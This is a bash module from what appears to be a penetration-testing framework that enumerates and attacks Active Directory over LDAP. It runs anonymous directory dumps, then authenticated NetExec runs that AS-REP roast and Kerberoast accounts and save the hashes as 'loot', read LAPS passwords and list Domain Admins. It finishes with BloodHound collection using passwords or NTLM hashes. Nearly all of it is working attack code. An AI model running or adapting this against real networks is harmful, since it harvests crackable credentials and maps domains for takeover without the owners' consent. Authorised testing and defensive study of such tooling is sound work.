# shellcheck shell=bash
# ldap.sh — 389/636/3268/3269 + Active Directory Web Services (9389).
#   L1 anon rootDSE + namingContexts (always try — many DCs allow)
#   L2 anon dump of users/computers via windapsearch/ldapsearch
#   L3 nxc ldap authed: pass-pol, asreproast, kerberoast, trusted-for-delegation, dnsdump,
#      user-desc, machine-passwords
#   L4 bloodhound-python collection (DCOnly then All)
#   L5 adidnsdump + certipy ADCS enum (passed through to ad.sh)
run() {
  local T="$WR_TARGET"
  local DC_IP="${WR_DC_IP:-$T}"
  local D="${WR_DOMAIN:-}"

  # ---- try to grab domain from rootDSE if not provided ----
  if [[ -z "$D" ]] && wr_have ldapsearch; then
    wr_run "L1 ldapsearch rootDSE (anon → find defaultNamingContext)" -- \
      ldapsearch -x -H "ldap://$DC_IP" -s base -b '' '(objectClass=*)' defaultNamingContext namingContexts
    D="$(ldapsearch -x -LLL -H "ldap://$DC_IP" -s base -b '' defaultNamingContext 2>/dev/null \
         | awk -F'DC=' 'NR==2{for(i=2;i<=NF;i++){gsub(",","",$i); printf (i==2?"":".") $i}}')"
    if [[ -n "$D" ]]; then
      wr_ok "domain auto-detected: $D"
      WR_DOMAIN="$D"; export WR_DOMAIN
    fi
  fi

  local BASE
  if [[ -n "$D" ]]; then
    BASE="DC=$(printf '%s' "$D" | sed 's/\./,DC=/g')"
  fi

  if wr_have ldapsearch && [[ -n "$BASE" ]]; then
    wr_run "L2 ldapsearch anon  — all users" -- \
      ldapsearch -x -H "ldap://$DC_IP" -b "$BASE" '(&(objectCategory=person)(objectClass=user))' sAMAccountName description userAccountControl
    wr_run "L2 ldapsearch anon  — all computers" -- \
      ldapsearch -x -H "ldap://$DC_IP" -b "$BASE" '(objectClass=computer)' sAMAccountName dNSHostName operatingSystem
    wr_run "L2 ldapsearch anon  — all groups" -- \
      ldapsearch -x -H "ldap://$DC_IP" -b "$BASE" '(objectCategory=group)' sAMAccountName description member
    wr_run "L2 ldapsearch anon  — AS-REP-able users (DONT_REQUIRE_PREAUTH)" -- \
      ldapsearch -x -H "ldap://$DC_IP" -b "$BASE" '(&(objectCategory=person)(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))' sAMAccountName
    wr_run "L2 ldapsearch anon  — SPN'd users (kerberoastable)" -- \
      ldapsearch -x -H "ldap://$DC_IP" -b "$BASE" '(&(objectCategory=person)(objectClass=user)(servicePrincipalName=*))' sAMAccountName servicePrincipalName
  fi

  if wr_have windapsearch; then
    wr_run "L2 windapsearch --dc-ip  (anon)" -- windapsearch --dc-ip "$DC_IP" -m metadata
  fi

  # ---- authed ldap via nxc ----
  local nxc; nxc="$(wr_nxc_bin)" || true
  if [[ -n "$nxc" && -n "$WR_USER" ]]; then
    local creds=( -u "$WR_USER" )
    [[ -n "$WR_HASH" ]] && creds+=( -H "$WR_HASH" ) || creds+=( -p "$WR_PASS" )
    [[ -n "$D" ]] && creds+=( -d "$D" )

    wr_run "L3 nxc ldap --users"                   -- "$nxc" ldap "$T" "${creds[@]}" --users
    wr_run "L3 nxc ldap --groups"                  -- "$nxc" ldap "$T" "${creds[@]}" --groups
    wr_run "L3 nxc ldap --dc-list"                 -- "$nxc" ldap "$T" "${creds[@]}" --dc-list
    wr_run "L3 nxc ldap --pass-pol"                -- "$nxc" ldap "$T" "${creds[@]}" --pass-pol
    wr_run "L3 nxc ldap --asreproast loot/asrep.hashes" -- "$nxc" ldap "$T" "${creds[@]}" --asreproast "$WR_LOOT/asrep.hashes"
    wr_run "L3 nxc ldap --kerberoasting loot/kerb.hashes" -- "$nxc" ldap "$T" "${creds[@]}" --kerberoasting "$WR_LOOT/kerb.hashes"
    wr_run "L3 nxc ldap --trusted-for-delegation"  -- "$nxc" ldap "$T" "${creds[@]}" --trusted-for-delegation
    wr_run "L3 nxc ldap --password-not-required"   -- "$nxc" ldap "$T" "${creds[@]}" --password-not-required
    wr_run "L3 nxc ldap --admin-count"             -- "$nxc" ldap "$T" "${creds[@]}" --admin-count
    wr_run "L3 nxc ldap --users-export"            -- "$nxc" ldap "$T" "${creds[@]}" --users-export "$WR_LOOT/users.txt"
    wr_run "L3 nxc ldap -M user-desc"              -- "$nxc" ldap "$T" "${creds[@]}" -M user-desc
    wr_run "L3 nxc ldap -M whoami"                 -- "$nxc" ldap "$T" "${creds[@]}" -M whoami
    wr_run "L3 nxc ldap -M get-desc-users"         -- "$nxc" ldap "$T" "${creds[@]}" -M get-desc-users
    wr_run "L3 nxc ldap -M get-network"            -- "$nxc" ldap "$T" "${creds[@]}" -M get-network
    wr_run "L3 nxc ldap -M laps"                   -- "$nxc" ldap "$T" "${creds[@]}" -M laps
    wr_run "L3 nxc ldap -M maq (ms-DS-MachineAccountQuota)" -- "$nxc" ldap "$T" "${creds[@]}" -M maq
    wr_run "L3 nxc ldap -M adcs"                   -- "$nxc" ldap "$T" "${creds[@]}" -M adcs
    wr_run "L3 nxc ldap -M group-mem -o group='Domain Admins'" -- \
      "$nxc" ldap "$T" "${creds[@]}" -M group-mem -o group='Domain Admins'

    # ---- bloodhound ----
    if wr_have bloodhound-python && [[ -n "$D" ]]; then
      local bhdir="$WR_LOOT/bloodhound"
      mkdir -p "$bhdir"
      if [[ -n "$WR_HASH" ]]; then
        wr_run "L4 bloodhound-python -c All (hash)" -- \
          bloodhound-python -u "$WR_USER" --hashes "$WR_HASH" -d "$D" -ns "$DC_IP" -c All -o "$bhdir/" --zip
      else
        wr_run "L4 bloodhound-python -c All (pass)" -- \
          bloodhound-python -u "$WR_USER" -p "$WR_PASS" -d "$D" -ns "$DC_IP" -c All -o "$bhdir/" --zip
      fi
    else
      wr_warn "install bloodhound-python:  pipx install bloodhound  (or bloodhound-ce)"
    fi
  fi
  wr_report "ldap" "- hashes: asrep.hashes / kerb.hashes if roastable  -  bloodhound/ zip for BH import"
}
